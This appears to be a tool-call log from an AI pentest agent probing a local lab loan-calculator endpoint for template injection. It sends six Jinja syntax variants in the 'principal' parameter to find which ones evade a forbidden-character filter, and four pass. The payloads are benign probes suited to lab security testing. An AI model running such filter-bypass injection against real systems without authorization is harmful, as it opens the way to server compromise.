# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrEw1T0MqNin3uDdPSPgvkot0N
- **Identifier**: bypass_syntax_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%print(10000)%}'
        - '{%if 1%}10000{%endif%}'
        - '{% for x in [0] %}10000{% endfor %}'
        - '{#c#}10000'
        - '{{''''}}10000'
        - '{%set x=1%}10000'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 134,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%2810000%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%2810000%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 319,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1947519468.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%2810000%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 134,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1718310282.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 56,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 346,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3782369341.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_received": true,
      "response_size": 310,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 134,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%23c%23%7D10000\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%23c%23%7D10000\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 309,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1049993760.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%23c%23%7D10000\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 56,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%7B%27%27%7D%7D10000\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%7B%27%27%7D%7D10000\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 314,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2871418974.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_received": true,
      "response_size": 310,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%7B%27%27%7D%7D10000\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 134,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+x%3D1%25%7D10000\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+x%3D1%25%7D10000\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 317,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1627228576.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:48:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 134\r\n\r\n\n        { \"loan_principal\": \"10000\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+x%3D1%25%7D10000\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1132244218.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 4,
    "400": 2
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%2810000%29%25%7D&term=60 -> status=200, body=134 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D&term=60 -> status=200, body=134 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D&term=60 -> status=400, body=56 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%23c%23%7D10000&term=60 -> status=200, body=134 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%7B%27%27%7D%7D10000&term=60 -> status=400, body=56 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+x%3D1%25%7D10000&term=60 -> status=200, body=134 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1132244218.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:4 400:2]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%2810000%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%2810000%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 134 bytes
Duration: 15ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%2810000%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1947519468.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "10000" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D&term=60
HTTPS: false
Status: 200
Size: 134 bytes
Duration: 13ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1718310282.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "10000" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #3 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D&term=60
HTTPS: false
Status: 400
Size: 56 bytes
Duration: 6ms
request #3 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3782369341.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.

--- Request #4 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%23c%23%7D10000&term=60
Path: /total_loan_payments?payment=100&principal=%7B%23c%23%7D10000&term=60
HTTPS: false
Status: 200
Size: 134 bytes
Duration: 8ms
request #4 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%23c%23%7D10000&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1049993760.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "10000" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #5 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%7B%27%27%7D%7D10000&term=60
Path: /total_loan_payments?payment=100&principal=%7B%7B%27%27%7D%7D10000&term=60
HTTPS: false
Status: 400
Size: 56 bytes
Duration: 7ms
request #5 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%7B%27%27%7D%7D10000&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2871418974.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.

--- Request #6 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+x%3D1%25%7D10000&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+x%3D1%25%7D10000&term=60
HTTPS: false
Status: 200
Size: 134 bytes
Duration: 9ms
request #6 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+x%3D1%25%7D10000&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1627228576.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:48:43 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "10000" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25print%2810000%29%25%7D&term=60 | 200 | 134 | 15ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25if+1%25%7D10000%7B%25endif%25%7D&term=60 | 200 | 134 | 13ms | 
3 | /total_loan_payments?payment=100&principal=%7B%25+for+x+in+%5B0%5D+%25%7D10000%7B%25+endfor+%25%7D&term=60 | 400 | 56 | 6ms | 
4 | /total_loan_payments?payment=100&principal=%7B%23c%23%7D10000&term=60 | 200 | 134 | 8ms | 
5 | /total_loan_payments?payment=100&principal=%7B%7B%27%27%7D%7D10000&term=60 | 400 | 56 | 7ms | 
6 | /total_loan_payments?payment=100&principal=%7B%25set+x%3D1%25%7D10000&term=60 | 200 | 134 | 9ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:4 400:2]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/15_do_http_request_bypass_syntax_variants/manifest.json)
